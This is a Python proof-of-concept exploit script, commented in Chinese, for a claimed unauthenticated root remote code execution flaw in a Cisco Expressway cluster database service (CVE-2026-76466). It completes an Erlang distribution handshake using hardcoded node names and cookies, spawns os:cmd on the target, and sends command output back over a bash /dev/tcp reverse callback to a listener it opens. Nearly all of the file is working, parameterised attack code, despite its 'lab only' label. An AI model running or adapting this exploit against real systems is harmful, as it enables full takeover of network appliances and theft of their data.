#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CVE-2026-76466 - Cisco Expressway cluster database service RCE (lab reproduction only)

攻击链:
  1. TLS 1.3 (TLS_AES_128_GCM_SHA256) 直连 4372, 服务端 verify_none -> 不校验客户端证书
  2. Erlang distribution 握手, 冒充 allow-list 中的常量节点名, 用对应的硬编码 cookie
     wombat@127.0.0.1 -> "wombat" / observer@127.0.0.1 -> "observer" / con@127.0.0.1 -> "TANDBERG"
     认证摘要: md5(cookie_text + str(challenge))     <- 实测验证
  3. 握手成功后发 DOP_SPAWN_REQUEST {29, ..., {os,cmd,1}, [monitor]},
     dist 内核直接 spawn, 以 root 身份执行任意命令; 命令输出经回连连接带回

仅用于自有实验环境验证。
"""
import argparse
import hashlib
import os
import socket
import ssl
import struct
import sys
import threading
import time

# ---------------------------------------------------------------- ETF 标签
VERSION = 131
SMALL_TUPLE = 104
LARGE_TUPLE = 105
SMALL_ATOM_UTF8 = 119
ATOM_UTF8 = 118
SMALL_INTEGER = 97
INTEGER = 98
NIL_EXT = 106
LIST_EXT = 108
STRING_EXT = 107
BINARY_EXT = 109
NEW_PID_EXT = 88
NEWER_REFERENCE_EXT = 90
DIST_HEADER = 68

DFLAG_DIST_HDR_ATOM_CACHE = 0x2000
OTP26_FLAGS = 0x0D07DF7FBD          # 从真实 OTP 26 节点抓包得到


# ---------------------------------------------------------------- ETF 编码
def e_atom(s: str) -> bytes:
    b = s.encode()
    if len(b) < 256:
        return bytes([SMALL_ATOM_UTF8, len(b)]) + b
    return bytes([ATOM_UTF8]) + struct.pack('>H', len(b)) + b


def e_small_int(i: int) -> bytes:
    return bytes([SMALL_INTEGER, i])


def e_bin(b) -> bytes:
    if isinstance(b, str):
        b = b.encode()
    return bytes([BINARY_EXT]) + struct.pack('>I', len(b)) + b


def e_tuple(*items: bytes) -> bytes:
    return bytes([SMALL_TUPLE, len(items)]) + b''.join(items)


def e_list(items) -> bytes:
    return (bytes([LIST_EXT]) + struct.pack('>I', len(items))
            + b''.join(items) + bytes([NIL_EXT]))


def e_string(s: str) -> bytes:
    b = s.encode()
    return bytes([STRING_EXT]) + struct.pack('>H', len(b)) + b


def e_pid(node: str, pid_id: int, serial: int, creation: int) -> bytes:
    return (bytes([NEW_PID_EXT]) + e_atom(node)
            + struct.pack('>III', pid_id, serial, creation))


def e_ref(node: str, creation: int, ids) -> bytes:
    return (bytes([NEWER_REFERENCE_EXT]) + struct.pack('>H', len(ids))
            + e_atom(node) + struct.pack('>I', creation)
            + b''.join(struct.pack('>I', i & 0xFFFFFFFF) for i in ids))


# ---------------------------------------------------------------- ETF 解码
class Reader:
    def __init__(self, data, pos=0, cache=None):
        self.d = data
        self.p = pos
        self.cache = cache or []

    def byte(self):
        v = self.d[self.p]
        self.p += 1
        return v

    def take(self, n):
        v = self.d[self.p:self.p + n]
        if len(v) != n:
            raise EOFError('short read')
        self.p += n
        return v

    def u16(self):
        return struct.unpack('>H', self.take(2))[0]

    def u32(self):
        return struct.unpack('>I', self.take(4))[0]

    def term(self):
        tag = self.byte()
        if tag == VERSION:
            return self.term()
        if tag == SMALL_TUPLE:
            return tuple(self.term() for _ in range(self.byte()))
        if tag == LARGE_TUPLE:
            return tuple(self.term() for _ in range(self.u32()))
        if tag == 82:                       # ATOM_CACHE_REF
            idx = self.byte()
            if idx < len(self.cache) and self.cache[idx]:
                return self.cache[idx]
            return f'<atom_cache_ref:{idx}>'
        if tag == SMALL_ATOM_UTF8:
            return self.take(self.byte()).decode('utf-8', 'replace')
        if tag == ATOM_UTF8:
            return self.take(self.u16()).decode('utf-8', 'replace')
        if tag == SMALL_INTEGER:
            return self.byte()
        if tag == INTEGER:
            return struct.unpack('>i', self.take(4))[0]
        if tag == STRING_EXT:
            return self.take(self.u16())
        if tag == BINARY_EXT:
            return self.take(self.u32())
        if tag == NIL_EXT:
            return []
        if tag == LIST_EXT:
            n = self.u32()
            items = [self.term() for _ in range(n)]
            self.term()
            return items
        if tag == NEW_PID_EXT:
            node = self.term()
            a, b, c = self.u32(), self.u32(), self.u32()
            return f'<{node}.{a}.{b}.{c}>'
        if tag == NEWER_REFERENCE_EXT:
            n = self.u16()
            node = self.term()
            creation = self.u32()
            ids = [self.u32() for _ in range(n)]
            return f'#Ref<{node}.{creation}.{ids}>'
        raise ValueError(f'unsupported tag {tag}')


# ---------------------------------------------------------------- 传输/协议
def recv_exact(sock, n: int) -> bytes:
    buf = b''
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError('connection closed by peer')
        buf += chunk
    return buf


def frame16(payload: bytes) -> bytes:
    """TLS 传输下 distribution 全程使用 4 字节长度前缀"""
    return struct.pack('>I', len(payload)) + payload


def recv16(sock) -> bytes:
    return recv_exact(sock, struct.unpack('>I', recv_exact(sock, 4))[0])


def digest(cookie: str, challenge: int) -> bytes:
    """md5(cookie_text + 十进制 challenge)"""
    return hashlib.md5((cookie + str(challenge)).encode()).digest()


def do_handshake(sock, node_name, flags, creation, cookie, verbose=True):
    nb = node_name.encode()
    payload = (b'N' + struct.pack('>Q', flags) + struct.pack('>I', creation)
               + struct.pack('>H', len(nb)) + nb)
    sock.sendall(frame16(payload))
    if verbose:
        print(f'[>] send_name  node={node_name} flags=0x{flags:016x} creation={creation}')

    status = recv16(sock)
    if status[:1] != b's':
        raise RuntimeError(f'unexpected status frame: {status.hex()}')
    st = status[1:].decode('utf-8', 'replace')
    if verbose:
        print(f'[<] send_status {st!r}')
    if st not in ('ok', 'ok_simultaneous'):
        raise RuntimeError(f'handshake rejected by peer: {st}')

    chal = recv16(sock)
    if chal[:1] != b'N':
        raise RuntimeError(f'unexpected challenge frame: {chal.hex()}')
    r = Reader(chal, 1)
    peer_flags = struct.unpack('>Q', r.take(8))[0]
    peer_chal = r.u32()
    peer_creation = r.u32()
    nlen = r.u16()
    peer_name = r.take(nlen).decode('utf-8', 'replace')
    if verbose:
        print(f'[<] send_challenge peer={peer_name} flags=0x{peer_flags:016x} '
              f'challenge=0x{peer_chal:08x} creation={peer_creation}')

    my_chal = int.from_bytes(os.urandom(4), 'big')
    d = digest(cookie, peer_chal)
    sock.sendall(frame16(b'r' + struct.pack('>I', my_chal) + d))
    if verbose:
        print(f'[>] challenge_reply challenge=0x{my_chal:08x} digest={d.hex()}')

    ack = recv16(sock)
    if ack[:1] != b'a' or len(ack) != 17:
        raise RuntimeError(f'unexpected ack frame: {ack.hex()}')
    expect = digest(cookie, my_chal)
    if verbose:
        print(f'[<] challenge_ack digest={ack[1:].hex()} '
              f'({"MATCH" if ack[1:] == expect else "MISMATCH"})')
    if ack[1:] != expect:
        raise RuntimeError('challenge ack mismatch: 说明 cookie 不正确')
    return peer_name


def read_frames(sock, seconds=8.0, verbose=True):
    sock.settimeout(0.5)
    end = time.time() + seconds
    buf = b''
    out = []
    while time.time() < end:
        try:
            chunk = sock.recv(65536)
            if not chunk:
                break
            buf += chunk
        except socket.timeout:
            continue
        while len(buf) >= 4:
            ln = struct.unpack('>I', buf[:4])[0]
            if len(buf) < 4 + ln:
                break
            pkt = buf[4:4 + ln]
            buf = buf[4 + ln:]
            out.append(pkt)
            if verbose:
                print(f'[<] frame len={ln} hex={pkt[:24].hex()}...')
    return out


def build_packet(ctrl: bytes, msg: bytes) -> bytes:
    """带 DistributionHeader(无 atom cache 引用) 的 4 字节帧"""
    header = bytes([131, 68, 0])          # 131, SMALL_TUPLE?, N=0 (无 atom cache)
    payload = header + ctrl + msg         # header 后的 term 不带 131
    return struct.pack('>I', len(payload)) + payload


def split_header(body: bytes):
    """切掉 DistributionHeader，返回 (剩余字节, atom cache 列表)"""
    if len(body) >= 3 and body[0] == VERSION and body[1] == DIST_HEADER:
        n = body[2]
        off = 3
        cache = []
        if n:
            fb = (n // 2) + 1
            flags = body[off:off + fb]
            off += fb
            long_atoms = False
            if n % 2 == 0:                    # N 为偶数时多半个字节放 LongAtoms
                long_atoms = bool(body[off] & 0x01)
                off += 1
            for i in range(n):
                b = flags[i // 2]
                new_flag = (b >> 4) if (i % 2) else (b & 0x0F)
                if new_flag & 0x8:
                    if long_atoms:
                        ln = struct.unpack('>H', body[off:off + 2])[0]
                        off += 2
                    else:
                        ln = body[off]
                        off += 1
                    cache.append(body[off:off + ln].decode('utf-8', 'replace'))
                    off += ln
                else:
                    cache.append(None)
        return body[off:], cache
    return body, []


def parse_reply(pkt: bytes):
    """解析带/不带 DistributionHeader 的帧，返回 (ctrl, msg)"""
    body, cache = split_header(pkt)
    if body[:1] == b'\x70':                   # 旧式 pass-through，无 header
        body = body[1:]
    try:
        r = Reader(body, 0, cache)
        ctrl = r.term()
        msg = r.term()
        return ctrl, msg
    except Exception:
        return None, None


def flatten(x):
    if isinstance(x, bytes):
        return x.decode('utf-8', 'replace')
    if isinstance(x, list):
        return ''.join(flatten(i) for i in x)
    if isinstance(x, tuple):
        return ' '.join(flatten(i) for i in x)
    return str(x)


def local_ip_for(target: str) -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((target, 9))
        return s.getsockname()[0]
    finally:
        s.close()


def shquote(s: str) -> str:
    return "'" + s.replace("'", "'\\''") + "'"


class Listener:
    """临时监听端口，接收目标机回连的命令输出"""

    def __init__(self, ip, port, timeout=30.0):
        self.data = b''
        self.conn_from = None
        self.srv = socket.socket()
        self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.srv.bind((ip, port))
        self.srv.listen(1)
        self.srv.settimeout(timeout)
        self.t = threading.Thread(target=self._run, daemon=True)
        self.t.start()

    def _run(self):
        try:
            c, addr = self.srv.accept()
            self.conn_from = addr
            c.settimeout(3.0)
            while True:
                try:
                    d = c.recv(4096)
                except socket.timeout:
                    break
                if not d:
                    break
                self.data += d
            c.close()
        except OSError:
            pass
        finally:
            self.srv.close()

    def wait(self, timeout=30.0):
        self.t.join(timeout)
        return self.data


def main():
    ap = argparse.ArgumentParser(
        description='CVE-2026-76466 Cisco Expressway clusterdb unauthenticated RCE PoC')
    ap.add_argument('-t', '--target', required=True, help='target IP')
    ap.add_argument('--port', type=int, default=4372)
    ap.add_argument('--servername', default=None, help='TLS SNI (default: target IP)')
    ap.add_argument('--cookie', default='wombat',
                    help="hardcoded cookie: wombat / observer / TANDBERG")
    ap.add_argument('--node', default='wombat@127.0.0.1',
                    help='allow-listed node: wombat@127.0.0.1 / observer@127.0.0.1 / con@127.0.0.1')
    ap.add_argument('--cmd', default='id', help='shell command to run on target')
    ap.add_argument('--lhost', default='auto', help='callback address, auto=detect local egress IP')
    ap.add_argument('--lport', type=int, default=4444)
    ap.add_argument('--no-callback', action='store_true',
                    help='do not receive output (blind execution)')
    ap.add_argument('--creation', type=int, default=4)
    ap.add_argument('--flags', default=None,
                    help='custom dist flags (hex), default clears dist-header bit')
    ap.add_argument('--cert', default=None, help='client certificate PEM (optional)')
    ap.add_argument('--key', default=None, help='client private key PEM (optional)')
    ap.add_argument('--quiet', action='store_true')
    a = ap.parse_args()
    v = not a.quiet

    flags = OTP26_FLAGS & ~DFLAG_DIST_HDR_ATOM_CACHE
    if a.flags:
        flags = int(a.flags, 0)

    listener = None
    runner = a.cmd
    if not a.no_callback:
        lhost = local_ip_for(a.target) if a.lhost == 'auto' else a.lhost
        try:
            listener = Listener(lhost, a.lport)
        except OSError as e:
            print(f'[!] cannot listen on {lhost}:{a.lport} ({e}), fallback to blind mode')
            a.no_callback = True
        else:
            inner = (f'exec 3<>/dev/tcp/{lhost}/{a.lport}; '
                     f'( {a.cmd} ) >&3 2>&3; exec 3>&-')
            runner = '/bin/bash -c ' + shquote(inner)
            if v:
                print(f'[*] reverse callback listener on {lhost}:{a.lport}')

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.minimum_version = ssl.TLSVersion.TLSv1_3
    ctx.maximum_version = ssl.TLSVersion.TLSv1_3
    try:
        ctx.set_ciphers('TLS_AES_128_GCM_SHA256')
    except ssl.SSLError:
        pass
    if a.cert and a.key:
        ctx.load_cert_chain(a.cert, a.key)

    raw = socket.create_connection((a.target, a.port), timeout=10)
    sock = ctx.wrap_socket(raw, server_hostname=a.servername or a.target)
    if v:
        print(f'[+] TLS {sock.version()} cipher={sock.cipher()[0]}')

    do_handshake(sock, a.node, flags, a.creation, a.cookie, verbose=v)
    if v:
        print(f'[+] authenticated: node {a.node} is allow-listed, cookie accepted')

    my_pid = e_pid(a.node, 1, 0, a.creation)
    my_ref = e_ref(a.node, a.creation, [0x11223344, 0, 0])
    # {SPAWN_REQUEST=29, ReqId, From, GroupLeader, {M,F,A}, OptList}
    ctrl = e_tuple(e_small_int(29), my_ref, my_pid, my_pid,
                   e_tuple(e_atom('os'), e_atom('cmd'), e_small_int(1)),
                   e_list([e_atom('monitor')]))
    args = e_list([e_string(runner)])
    sock.sendall(build_packet(ctrl, args))
    if v:
        print('[>] SPAWN_REQUEST os:cmd/1 sent')

    reason = None
    for f in read_frames(sock, seconds=6.0, verbose=v):
        ctrl2, msg = parse_reply(f)
        if isinstance(ctrl2, tuple) and ctrl2 and ctrl2[0] == 28 and msg is not None:
            reason = msg
    sock.close()
    if v and reason is not None:
        print(f'[*] spawn reason: {flatten(reason)}')

    if listener is not None:
        data = listener.wait(30.0)
        print('=' * 62)
        if data:
            print('[+] command output:')
            sys.stdout.write(data.decode('utf-8', 'replace'))
        else:
            print('[-] no callback data received')
        print('=' * 62)
        return 0 if data else 2
    return 0


if __name__ == '__main__':
    try:
        sys.exit(main())
    except Exception as e:
        print(f'[!] failed: {e}', file=sys.stderr)
        sys.exit(1)
